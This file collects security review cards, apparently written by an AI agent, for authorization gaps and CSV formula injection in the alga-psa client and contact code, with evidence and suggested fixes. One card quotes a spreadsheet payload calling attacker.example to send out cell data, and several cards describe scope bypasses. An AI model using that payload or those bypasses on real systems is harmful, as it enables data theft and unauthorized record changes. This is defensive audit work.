# Source findings (verbatim)
Lossless copy of every security follow-up card this plan consolidates. Do not edit; PRD.md and features.json are the working artifacts.

---

## Source card `3e65adad-6d73-522d-8893-1830f5bf01c2`: Security: authz in deleteClient

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4304** · merge `fa6d5677057c` · review card `293a517b-01fd-5977-bce5-85e29a214d3c`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `packages/clients/src/actions/clientActions.ts:1161-1161` (`deleteClient`)
   - Check: Single-client technicians can delete clients outside their portfolio
   - Fingerprint: `packages/clients/src/actions/clientActions.ts#deleteClient`

   **Evidence**
   The PR adds a closed single-client starter whose client:update rule is portfolio-scoped (packages/authorization/src/bundles/starterBundles.ts:87); delete inherits update rules (packages/authorization/src/kernel/actionAliases.ts:5). However, deleteClient checks only coarse client:delete permission at packages/clients/src/actions/clientActions.ts:1161, accepts any tenant client ID at lines 1180-1184, and deletes it at lines 1318-1320 without a kernel decision. PSA Technician receives client:delete by default (server/migrations/utils/permissions/catalog.cjs:122), so a technician assigned portfolio A can invoke this action for an otherwise deletable client B. The vulnerable action predates and was not changed by the merged PR; the PR's new starter makes the missing enforcement directly security-relevant.

   **Suggested fix**
   Create a shared client mutation authorizer that resolves the subject and full assigned rules inside the write transaction, then calls authorizeMutation with the locked client record. Apply it consistently to client create, update, and delete paths.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `30a834ba-514a-51e6-bfb2-638641588f2a`: Security: authz in updateClient

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4291** · merge `466020252337` · review card `7d805cd4-2723-53a7-8146-0cee47aa723e`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `packages/clients/src/actions/clientActions.ts:284-284` (`updateClient`)
   - Check: Client mutation actions can modify or delete clients hidden by bundle scope
   - Fingerprint: `packages/clients/src/actions/clientActions.ts#updateClient`

   **Evidence**
   The investigation found this pre-existing defect elsewhere. updateClient checks only the coarse client:update permission (packages/clients/src/actions/clientActions.ts:284-293); for internal users that helper delegates directly to RBAC without record scope (packages/clients/src/lib/authHelpers.ts:132-144). It then loads and updates the tenant client solely by attacker-supplied clientId (packages/clients/src/actions/clientActions.ts:319-321,384-387), without calling scope.permits(). deleteClient follows the same pattern before destructive deletion (packages/clients/src/actions/clientActions.ts:1161-1183,1218). A selected-client-restricted user retaining client:update or client:delete can submit a known out-of-scope UUID and alter or delete a client they cannot read.

   **Suggested fix**
   Introduce a shared mutation authorization gate that evaluates both the requested action and its read prerequisite against the target record inside the mutation transaction. Apply it to every client update, delete, archive, logo, location, and bulk mutation rather than patching individual actions.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `bfe80f5a-1a70-5f8c-8b3b-c61db7537008`: Security: authz in getClientPulse

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4298** · merge `5b6086a639d5` · review card `f88cb3b3-e2a3-5995-ad67-03e4c9afbdc7`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `packages/clients/src/actions/clientPulseActions.ts:1072-1072` (`getClientPulse`)
   - Check: Client Pulse accepts an out-of-scope client ID and returns the client's command-center data
   - Fingerprint: `packages/clients/src/actions/clientPulseActions.ts#getClientPulse`

   **Evidence**
   The action checks only coarse client:read (packages/clients/src/actions/clientPulseActions.ts:1072-1080). It loads the attacker-supplied clientId directly without createClientScopeContext or permits() (lines 1102-1123), then returns contacts, locations, notes, record data, and permission-dependent billing, asset, inventory, document, and ticket summaries (lines 1132-1177). A client-A-restricted internal user with the relevant coarse permissions can submit client B's ID and receive client B's data. PR #4298 modified only the ticket subsection; the missing parent-client authorization was found elsewhere in the touched action.

   **Suggested fix**
   Resolve one ClientScopeContext inside the transaction and require permits('client', clientId) before loading the client or any child section. Return not-found for an out-of-scope ID and reuse that admitted client relation throughout the action.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `dd6d8388-ff1c-5e8e-b32d-de53ab0a6427`: Security: authz in deleteContact

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4305** · merge `16e88d614dbf` · review card `bdfca610-43ab-5a78-a2cd-6ef30a61214c`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `packages/clients/src/actions/contact-actions/contactActions.tsx:511-511` (`deleteContact`)
   - Check: The contact server action deletes records outside the caller's client scope
   - Fingerprint: `packages/clients/src/actions/contact-actions/contactActions.tsx#deleteContact`

   **Evidence**
   deleteContact checks only coarse contact:delete RBAC at packages/clients/src/actions/contact-actions/contactActions.tsx:511, then looks up the caller-supplied contact ID without client-scope authorization at :513-517. It proceeds to delete the contact's phone numbers, email addresses, comments, invitations, document data, mappings, and contact row at :530-570. An authenticated internal user assigned a client-A-only bundle can invoke the exported server action with a known client-B contact UUID and delete that out-of-scope contact and its dependent data. This code was not changed by the merged PR; the investigation found the same missing-scope pattern in the corresponding action layer.

   **Suggested fix**
   Move contact deletion into one shared authorized command used by REST and server actions. Within its transaction, evaluate contact:delete through the authorization kernel, including the read prerequisite, and conceal denied records as not found before dependency inspection or deletion.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `e13051d7-a406-5da5-813a-ee99652a3e64`: Security: authz in updateContact

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4291** · merge `466020252337` · review card `7d805cd4-2723-53a7-8146-0cee47aa723e`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `packages/clients/src/actions/contact-actions/contactActions.tsx:875-875` (`updateContact`)
   - Check: Contact mutation actions can alter contacts belonging to out-of-scope clients
   - Fingerprint: `packages/clients/src/actions/contact-actions/contactActions.tsx#updateContact`

   **Evidence**
   The investigation found this pre-existing defect elsewhere. updateContact checks only coarse contact:update permission (packages/clients/src/actions/contact-actions/contactActions.tsx:875-887), loads the contact directly by the submitted contact_name_id (packages/clients/src/actions/contact-actions/contactActions.tsx:934-939), and updates its identity, email, client assignment, phone numbers, and other fields without a bundle-scope decision (packages/clients/src/actions/contact-actions/contactActions.tsx:955-980). deleteContact similarly checks coarse delete permission and reads/deletes solely by ID (packages/clients/src/actions/contact-actions/contactActions.tsx:479-514). A restricted user who knows an out-of-scope contact UUID can modify, move, deactivate, or delete that contact.

   **Suggested fix**
   Use the same transaction-bound mutation authorization gate as client mutations, requiring the target contact to pass its read policy before update or delete. When client_id changes, authorize both the original record and the proposed destination client.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `fde7eee5-1cc3-5d61-ad94-47355e4909f2`: Security: authz in getContactStats

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4298** · merge `5b6086a639d5` · review card `f88cb3b3-e2a3-5995-ad67-03e4c9afbdc7`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `packages/clients/src/actions/contact-actions/contactBentoActions.ts:177-177` (`getContactStats`)
   - Check: Contact stats crosses both contact row scope and ticket permission boundaries
   - Fingerprint: `packages/clients/src/actions/contact-actions/contactBentoActions.ts#getContactStats`

   **Evidence**
   getContactStats accepts an arbitrary contactId and checks only coarse contact:read (packages/clients/src/actions/contact-actions/contactBentoActions.ts:177-183). It never calls createClientScopeContext.permits('contact', contactId), yet queries and returns that contact's latest interaction title/date and survey statistics (lines 185-223). It also invokes fetchTicketSummary and exposes ticket counts without checking ticket:read (lines 186-211); the adjacent getContactTicketsSummary correctly requires ticket:read at lines 167-174. Thus a client-restricted contact reader can read metadata for an out-of-scope contact, and a contact-only role can infer ticket volume and urgency. PR #4298 added ticket row narrowing but these authorization omissions predate it.

   **Suggested fix**
   First authorize the contact ID through ClientScopeContext and conceal out-of-scope records. Independently require ticket:read before computing ticket aggregates, or omit the ticket section when that permission is absent.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `e4b3d4fc-b62f-5b4c-8ce7-2b5433b687c5`: Security: authz in ClientService.list

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4291** · merge `466020252337` · review card `7d805cd4-2723-53a7-8146-0cee47aa723e`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `server/src/lib/api/services/ClientService.ts:264-264` (`ClientService.list`)
   - Check: The REST clients endpoint ignores user and API-key bundle scope
   - Fingerprint: `server/src/lib/api/services/ClientService.ts#ClientService.list`

   **Evidence**
   The investigation found this pre-existing defect elsewhere. ApiBaseController preserves apiKeyId in the authenticated context (server/src/lib/api/controllers/ApiBaseController.ts:83-90), but list() performs only a coarse permission check before calling the service (server/src/lib/api/controllers/ApiBaseController.ts:226-262). ClientService.list then constructs data and count queries over every tenant client without any authorization predicate (server/src/lib/api/services/ClientService.ts:264-310). An API key assigned a selected-client bundle, or bound to a restricted user, can call GET /api/v1/clients and receive out-of-scope client records and an unrestricted total.

   **Suggested fix**
   Make REST services consume an authorization principal carrying both user and apiKeyId, then apply a general resource-scope compiler to data, count, and detail queries. The same service-layer guard should protect create, update, and delete so REST and server actions share policy semantics.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `4e3c3f7c-1886-5eda-b8f1-e82f991dd7f1`: Security: authz in ContactService.list

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4291** · merge `466020252337` · review card `7d805cd4-2723-53a7-8146-0cee47aa723e`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `server/src/lib/api/services/ContactService.ts:167-167` (`ContactService.list`)
   - Check: The REST contacts endpoint returns out-of-scope contact PII
   - Fingerprint: `server/src/lib/api/services/ContactService.ts#ContactService.list`

   **Evidence**
   The investigation found this pre-existing defect elsewhere. GET /api/v1/contacts reaches ApiBaseController.list(), which checks only contact:read before delegating to ContactService. ContactService.list builds its data and count queries over all tenant contacts, joins client and phone information, and returns hydrated phone numbers, avatars, locations, and tags without applying contact bundle scope (server/src/lib/api/services/ContactService.ts:167-238). A restricted API key or user-bound key can therefore enumerate contacts of unauthorized clients, including their email, phone, and location data.

   **Suggested fix**
   Apply the API-aware authorization scope to both contact data and count queries before joins, pagination, or hydration. Reuse that authorization-aware service seam for contact detail, search, export, and mutation endpoints.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `bf962261-d51e-5acb-8b30-2b1397cdfb76`: Security: authz in ContactService.update

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4080** · merge `ffde5f4c6e0b` · review card `c9678588-6e44-5e61-aff1-3e0cd1e3433d`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `server/src/lib/api/services/ContactService.ts:406-406` (`ContactService.update`)
   - Check: REST contact deactivation leaves the linked portal account active
   - Fingerprint: `server/src/lib/api/services/ContactService.ts#ContactService.update`

   **Evidence**
   This was found elsewhere and was not introduced by PR #4080. `PUT /api/v1/contacts/{id}` reaches `ContactService.update` through server/src/app/api/v1/contacts/[id]/route.ts:22-27, and the update schema accepts `is_inactive` at server/src/lib/api/schemas/contact.ts:121-145. `ContactService.update` changes only the contact and emits events at server/src/lib/api/services/ContactService.ts:406-473; it does not deactivate linked client users. The equivalent web action explicitly updates linked `users` rows at packages/clients/src/actions/contact-actions/contactActions.tsx:986-989. A portal user whose contact is deactivated through REST therefore retains `users.is_inactive=false` and an existing session. For example, the client document route serves bytes through server/src/app/api/client-portal/documents/[documentId]/file/route.ts:30-61; its resolver validates only the user row's inactive flag at packages/client-portal/src/lib/clientDocumentAccess.ts:93-110, while the contact visibility resolver does not reject `contacts.is_inactive` at packages/authorization/src/portal/visibility.server.ts:156-176. The deactivated former contact can therefore continue accessing client-visible documents and other portal surfaces. `alga-dev risk check` returned no accepted or same-file risk entries.

   **Suggested fix**
   Centralize the contact lifecycle transition and, within the same transaction as every UI, REST, and bulk deactivation, mark all linked client users inactive. Add a behavioral REST test proving an existing portal session is rejected immediately after contact deactivation.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `e6e9540e-7928-56db-b16e-499dd9e70103`: Security: injection in exportContacts

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4121** · merge `67a30765fd98` · review card `5228a22e-95ae-5923-8ccb-157137da673d`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **injection** · medium — `server/src/lib/api/services/ContactService.ts:687-687` (`exportContacts`)
   - Check: Contact CSV export emits attacker-controlled spreadsheet formulas
   - Fingerprint: `server/src/lib/api/services/ContactService.ts#exportContacts`

   **Evidence**
   A client-portal user with client:update can rename a location belonging to their own client through clientLocationActions.ts:310-375, and the location schema accepts formula-prefixed names. The merged PR adds linked and primary location names directly to exported cells at ContactService.ts:681-683. The serializer at ContactService.ts:687-689 only quotes CSV syntax and does not neutralize leading spreadsheet operators, so a name such as =WEBSERVICE("https://attacker.example/?v="&C2) is evaluated when an MSP user opens the export in a supporting spreadsheet application, potentially causing outbound requests involving adjacent exported data. The repository's canonical unparseCSV helper at packages/core/src/lib/csvParser.ts:91-107 explicitly neutralizes these prefixes. The unsafe manual serializer predates the PR, but the merged PR introduced this client-portal-controlled location-name path into it.

   **Suggested fix**
   Replace the hand-written CSV serialization with the canonical unparseCSV helper so formula-prefix neutralization applies to every cell. Add a behavioral export test showing a formula-prefixed location name is emitted as inert text.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `2b582bbd-c597-56e2-9560-53e1a367eedd`: Security: injection in ContactService.exportContacts

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4299** · merge `a98bbb64f782` · review card `aec912e1-7987-551d-a247-24670a1a5937`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **injection** · medium — `server/src/lib/api/services/ContactService.ts:714-714` (`ContactService.exportContacts`)
   - Check: Contact CSV export permits stored spreadsheet-formula injection
   - Fingerprint: `server/src/lib/api/services/ContactService.ts#ContactService.exportContacts`

   **Evidence**
   This vulnerability was found elsewhere; the PR changed query narrowing but did not introduce the CSV encoder. An authenticated user who can create or update a contact can store a full name, email, role, client name, or location value beginning with =, +, -, @, tab, or carriage return through ContactService.ts:304-323. exportContacts places those values into cells at lines 692-711 and only escapes double quotes at lines 713-715. Quoting a CSV field does not stop spreadsheet evaluation, so a formula such as a WEBSERVICE expression executes when a manager opens the export and can transmit adjacent row data. The repository's shared unparseCSV already neutralizes these prefixes at csvParser.ts:91-107.

   **Suggested fix**
   Route contact exports through the shared safe CSV serializer, or extract and reuse its formula-neutralizing cell encoder before RFC 4180 quoting.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `3e864043-be86-5388-ba0b-6e649eaca7a5`: Security: authz in ContactModel.updateContact

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/3700** · merge `801e78e7919f` · review card `c4b8bd74-a8e4-5086-a0e4-984e4e3ceaf8`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `shared/models/contactModel.ts:1088-1088` (`ContactModel.updateContact`)
   - Check: Moving a contact between clients leaves old tickets emailing confidential content to the moved contact
   - Fingerprint: `shared/models/contactModel.ts#ContactModel.updateContact`

   **Evidence**
   This pre-existing defect was found elsewhere during the PR-inspired investigation; PR #3700 did not introduce it. ContactModel.updateContact recognizes a client change and cleans up manager and location relationships, but then updates contacts.client_id without updating, clearing, or rejecting existing ticket references (shared/models/contactModel.ts:1088-1113,1159-1162). The ticket foreign key covers only tenant and contact_name_id, not client_id (server/migrations/202409071803_initial_schema.cjs:244-272), so tickets for Client A remain associated with the contact after it is moved to Client B. The email subscriber likewise joins contacts to tickets solely by contact_name_id (server/src/lib/eventBus/subscribers/ticketEmailSubscriber.ts:307-317); on a later TICKET_UPDATED event it selects that contact's email (lines 1673-1677), includes the old Client A ticket description (lines 1759-1789), and sends it externally using the client-facing template (lines 1843-1863). Thus a user with contact:update can move a contact to another client and cause subsequent updates to an old-client ticket to disclose that ticket's title, description, and metadata to the now-foreign contact.

   **Suggested fix**
   Enforce the contact/client relationship as a database invariant, preferably with a composite foreign key from tickets(tenant, contact_name_id, client_id) to contacts(tenant, contact_name_id, client_id). Until that is available, reject a client move while client-owned records still reference the contact or transactionally detach/reassign those records. Also make notification joins require both contact ID and client ID so existing inconsistent rows fail closed, and migrate existing mismatches.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.

---

## Source card `e9835eb4-1538-50bb-a7c3-3002f9c25197`: Security: authz in getContacts

**From the security review of https://github.com/Nine-Minds/alga-psa/pull/4121** · merge `67a30765fd98` · review card `5228a22e-95ae-5923-8ccb-157137da673d`

> An agent investigated the merged diff and the threads it suggested. Its findings are judgments with evidence, not proofs.

### Findings (1)
1. **authz** · high — `server/src/lib/api/controllers/ApiClientController.ts:96-96` (`getContacts`)
   - Check: Client-read API principals can bypass contact-read permission
   - Fingerprint: `server/src/lib/api/controllers/ApiClientController.ts#getContacts`

   **Evidence**
   GET /api/v1/clients/{id}/contacts authenticates an internal API-key principal, but ApiClientController.ts:95-97 checks only the controller's client:read permission. ApiClientController.ts:124-139 then returns ContactService.list results containing full contact fields, phones, notes, work arrangement, and linked location addresses. Consequently, a custom-role principal granted client:read but denied contact:read can enumerate protected contacts. The intended boundary is demonstrated by ApiContactController.ts:43-54, which requires contact:read, and by the PR's analogous clientLocationActions.ts:178-191 action, which requires both permissions. The missing check predates the merged PR; the PR expanded the exposed data with location information.

   **Suggested fix**
   Require both client:read and contact:read before executing the nested contact query, using a reusable resource-specific permission check. Add a behavioral API test proving a principal with client:read but without contact:read receives 403.
### How to work this card
1. Confirm the finding by reading the code at each fingerprint (on main, at or after the merge commit). Trace the data flow the evidence describes.
2. If it is real, fix it and add a regression test that fails without the fix.
3. If it is not, do not change code: record why on this card (a fact citing file:line) and put it to the captain.
4. During Prepare Human Review, demonstrate each finding's resolution with the relevant runtime/regression-test evidence, or its refutation with pinned code evidence. Disclose anything not established so the captain can judge it.

Acceptance: the human review guide accounts for every finding above: fixed with a behavioral regression test, or refuted with concrete code evidence. The captain reviews that evidence and approves the card; no separate AI verification is required.
